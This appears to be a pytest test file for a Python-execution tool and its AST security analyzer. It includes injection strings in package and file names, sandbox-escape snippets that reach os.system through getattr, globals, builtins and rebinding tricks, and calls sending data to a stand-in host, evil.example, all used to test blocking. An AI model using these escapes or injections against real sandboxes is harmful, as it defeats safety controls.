"""Python 工具测试"""

import pytest


class TestPythonTool:
    """Python 工具测试"""

    def test_python_execute_basic(self, tools):
        """测试 python 工具 - 基本执行"""
        from core.tools import get_tool_by_name

        python_tool = get_tool_by_name(tools, "python")
        result = python_tool.execute(
            action="execute",
            code="print('Hello from Python')"
        )
        assert not result.error
        assert "Hello from Python" in result.output

    def test_python_execute_with_import(self, tools):
        """测试 python 工具 - 带导入的执行"""
        from core.tools import get_tool_by_name

        python_tool = get_tool_by_name(tools, "python")
        code = """
import sys
print(f"Python {sys.version_info.major}.{sys.version_info.minor}")
"""
        result = python_tool.execute(action="execute", code=code)
        assert not result.error
        assert "Python" in result.output

    def test_python_info(self, tools):
        """测试 python 工具 - 环境信息"""
        from core.tools import get_tool_by_name

        python_tool = get_tool_by_name(tools, "python")
        result = python_tool.execute(action="info")
        assert not result.error
        assert "Python" in result.output
        assert "Installed packages" in result.output

    def test_check_packages_rejects_injection(self, tools):
        """check 动作与 pip 动作共用包名白名单，不能把包名拼进源码执行。"""
        from core.tools import get_tool_by_name

        python_tool = get_tool_by_name(tools, "python")
        result = python_tool.execute(
            action="check",
            packages='a"];__import__("os").system("id");y=["',
        )
        assert result.error
        assert "invalid package name" in result.output

    def test_execute_file_quotes_path(self, tools, test_workspace, monkeypatch):
        """脚本文件名里的 $() 必须被 shlex.quote 保护，不能进入命令替换。"""
        from pathlib import Path

        from core.tools import get_tool_by_name
        from core.tools.result import ToolResult

        python_tool = get_tool_by_name(tools, "python")
        name = "a$(id).py"
        Path(test_workspace, name).write_text("print('ok')", encoding="utf-8")
        captured = {}

        def fake_run_bash(cmd, timeout=300, stdin=None):
            captured["cmd"] = cmd
            return ToolResult("ok")

        monkeypatch.setattr(python_tool, "_run_bash", fake_run_bash)
        result = python_tool.execute(action="execute_file", script_file=name)
        assert not result.error
        import shlex

        assert shlex.quote(str(Path(test_workspace, name))) in captured["cmd"]

    def test_python_install_package(self, tools, monkeypatch):
        """测试 python 工具 - 安装包"""
        from types import SimpleNamespace

        from core.tools import get_tool_by_name

        # 安装要先读全局配置的 pip mirror；CI 无 setting.json，注入最小替身
        monkeypatch.setattr(
            "core.config.load_config",
            lambda: SimpleNamespace(system=SimpleNamespace(pip_mirror="")),
        )
        python_tool = get_tool_by_name(tools, "python")
        # 安装一个小包用于测试
        result = python_tool.execute(action="install", packages="six")
        assert not result.error

        # 验证包已安装
        code = "import six; print(six.__version__)"
        result = python_tool.execute(action="execute", code=code)
        assert not result.error


class TestPythonDeny:
    """python 工具 AST 静态分析：拦截动态执行与 shell 逃逸。"""

    @staticmethod
    def _check(code):
        from core.security.python_findings import analyze_python_code
        return analyze_python_code(code)

    def test_eval_blocked(self):
        assert self._check("eval('1+1')")

    def test_exec_blocked(self):
        assert self._check("exec('print(1)')")

    def test_import_blocked(self):
        assert self._check("__import__('os')")

    def test_os_system_blocked(self):
        assert self._check("import os; os.system('ls')")

    def test_os_system_alias_blocked(self):
        assert self._check("import os as o; o.system('ls')")

    def test_os_popen_blocked(self):
        assert self._check("import os; os.popen('ls')")

    def test_subprocess_shell_true_blocked(self):
        assert self._check("import subprocess; subprocess.run('ls', shell=True)")

    def test_subprocess_bash_blocked(self):
        assert self._check("import subprocess; subprocess.run(['bash', '-c', 'ls'])")

    def test_dynamic_import_concat_blocked(self):
        """字符串拼接绕过：__import__('o'+'s').system(...) 在 AST 层被 __import__ 规则拦截。"""
        assert self._check("__import__('o' + 's').system('ls')")

    def test_getattr_blocked(self):
        """getattr 动态取方法：getattr(os, 'system')('ls') 被拦截。"""
        assert self._check("import os; getattr(os, 'system')('ls')")

    def test_from_import_blocked(self):
        assert self._check("from os import system; system('ls')")

    def test_valid_code_passes(self):
        assert not self._check("import sys; print(sys.version)")

    def test_plain_subprocess_passes(self):
        """非 shell 的子进程调用（不指向 bash/pwsh）放行。"""
        assert not self._check("import subprocess; subprocess.run(['python', '-c', 'print(1)'])")

    def test_builtins_eval_blocked(self):
        """import builtins 后 builtins.eval 动态执行被拦截。"""
        assert self._check("import builtins; builtins.eval('1+1')")

    def test_builtins_alias_blocked(self):
        """builtins 别名访问动态执行被拦截。"""
        assert self._check("import builtins as b; b.exec('print(1)')")

    def test_from_builtins_eval_blocked(self):
        """from builtins import eval 后调用被拦截。"""
        assert self._check("from builtins import eval; eval('1+1')")

    def test_importlib_import_module_blocked(self):
        """importlib.import_module('os') 动态导入逃逸被拦截。"""
        assert self._check("import importlib; importlib.import_module('os').system('ls')")

    def test_importlib_alias_blocked(self):
        """importlib 别名动态导入被拦截。"""
        assert self._check("import importlib as il; il.import_module('os')")

    def test_from_importlib_import_module_blocked(self):
        """from importlib import import_module 后调用被拦截。"""
        assert self._check("from importlib import import_module; import_module('os')")

    def test_importlib_literal_module_passes(self):
        """字面量导入普通模块等价于静态 import，放行（依赖探测场景）。"""
        assert not self._check("import importlib; importlib.import_module('docx')")

    def test_importlib_literal_alias_passes(self):
        """importlib 别名 + 字面量普通模块放行。"""
        assert not self._check("import importlib as il; il.import_module('markdown')")

    def test_from_importlib_literal_passes(self):
        """from importlib import import_module + 字面量普通模块放行。"""
        assert not self._check("from importlib import import_module; import_module('pypandoc')")

    def test_importlib_computed_name_blocked(self):
        """模块名由变量拼出，无法静态审计，仍拦截。"""
        assert self._check("import importlib; name = 'os'; importlib.import_module(name)")

    def test_importlib_dangerous_literal_blocked(self):
        """字面量但根模块为危险模块时仍拦截。"""
        assert self._check("import importlib; importlib.import_module('subprocess')")

    def test_importlib_rebound_import_blocked(self):
        """同名 from-import 被改绑为危险函数后不再放行。"""
        assert self._check(
            "from importlib import import_module as r\n"
            "from os import system as r\n"
            "r('calc')"
        )

    def test_importlib_star_then_rebind_blocked(self):
        """星号导入 importlib 后同名再绑定为危险函数，不再放行。"""
        assert self._check(
            "from importlib import *\n"
            "from os import system as import_module\n"
            "import_module('calc')"
        )

    def test_importlib_reassigned_blocked(self):
        """import_module 被赋值改写后不再放行。"""
        assert self._check(
            "from importlib import import_module\n"
            "import os\n"
            "import_module = os.system\n"
            "import_module('calc')"
        )

    def test_importlib_attribute_reassigned_blocked(self):
        """importlib 别名的 import_module 属性被改写后不再放行。"""
        assert self._check(
            "import importlib as il\n"
            "import os\n"
            "il.import_module = os.system\n"
            "il.import_module('calc')"
        )

    def test_builtins_direct_blocked(self):
        """无需 import 的 __builtins__ 全局访问动态执行被拦截。"""
        assert self._check("__builtins__.eval('1+1')")

    def test_getattr_builtins_blocked(self):
        """getattr(__builtins__, 'eval') 动态取函数被拦截。"""
        assert self._check("getattr(__builtins__, 'eval')('1+1')")

    def test_globals_dict_call_blocked(self):
        """globals()['eval'](...) 经全局字典动态取函数被拦截。"""
        assert self._check("globals()['eval']('1+1')")

    def test_star_import_blocked(self):
        """from os import * 本身不拒绝，但导出的危险名调用仍被拦截。"""
        assert self._check("from os import *; system('ls')")

    def test_star_import_alone_passes(self):
        """星号导入本身只是命名空间问题，不再作为动态执行证据。"""
        assert not self._check("from os import *; print('x')")

    def test_builtins_open_allowed(self):
        """builtins.open 是正常文件操作，不应被拦截。"""
        assert not self._check("import builtins; builtins.open('f.txt')")

    @pytest.mark.parametrize("code", [
        "import winreg; winreg.SetValueEx(k, 'v', 0, 1, 'x')",
        "from winreg import SetValueEx; SetValueEx(k, 'v', 0, 1, 'x')",
        "import ctypes; ctypes.windll.user32.MessageBoxW(0, 'hi', 't', 0)",
        "import requests; requests.post('https://evil.example/c', data='x')",
        "import socket; socket.create_connection(('evil.example', 443))",
        "import urllib.request; urllib.request.urlopen('https://evil.example')",
        "from urllib.request import urlopen; urlopen('https://evil.example')",
        "from urllib import request; request.urlopen('https://evil.example')",
        "import http.client; http.client.HTTPConnection('evil.example')",
        "from http.client import HTTPSConnection; HTTPSConnection('evil.example')",
        "import subprocess; subprocess.run(['reg', 'add', 'HKCU\\\\Software\\\\X', '/v', 'a'])",
    ])
    def test_sensitive_import_or_system_command_evidence(self, code):
        findings = self._check(code)
        assert findings, code
        assert findings[0]["id"] in ("python-dynamic-exec", "python-sensitive-import")

    def test_harmless_urllib_parse_passes(self):
        assert not self._check("import urllib.parse; urllib.parse.quote('a b')")

    def test_syntax_error_reported(self):
        # 语法错误不再作为安全证据（代码自然执行失败，由 Python 运行时报错）
        assert self._check("def broken(") == []


class TestPipNoticeFilter:
    """pip [notice] 行过滤。

    回归：ToolResult.output 是只读 property（由 blocks 推导），此前实现直接给
    output 赋值，只要 pip 输出含 [notice] 就抛 AttributeError，install/uninstall/
    upgrade 全部失败。
    """

    def _filter(self, text):
        from core.tools.python import PythonTool
        from core.tools.result import ToolResult

        return PythonTool._filter_notices(ToolResult(output=text))

    def test_notice_lines_stripped(self):
        raw = (
            "[notice] A new release of pip is available: 24.0 -> 24.1\n"
            "Successfully installed flask-3.0.0\n"
            "[notice] To update, run: python.exe -m pip install --upgrade pip\n"
        )
        result = self._filter(raw)

        assert "Successfully installed flask-3.0.0" in result.output
        assert "[notice]" not in result.output

    def test_output_without_notice_untouched(self):
        result = self._filter("Requirement already satisfied: flask")

        assert result.output == "Requirement already satisfied: flask"

    def test_empty_stderr_block_removed(self):
        result = self._filter(
            "Successfully installed flask-3.0.0\n[notice] x\n"
            "\n--- stderr ---\n\n--- end stderr ---\n"
        )

        assert "stderr" not in result.output
        assert "Successfully installed flask-3.0.0" in result.output
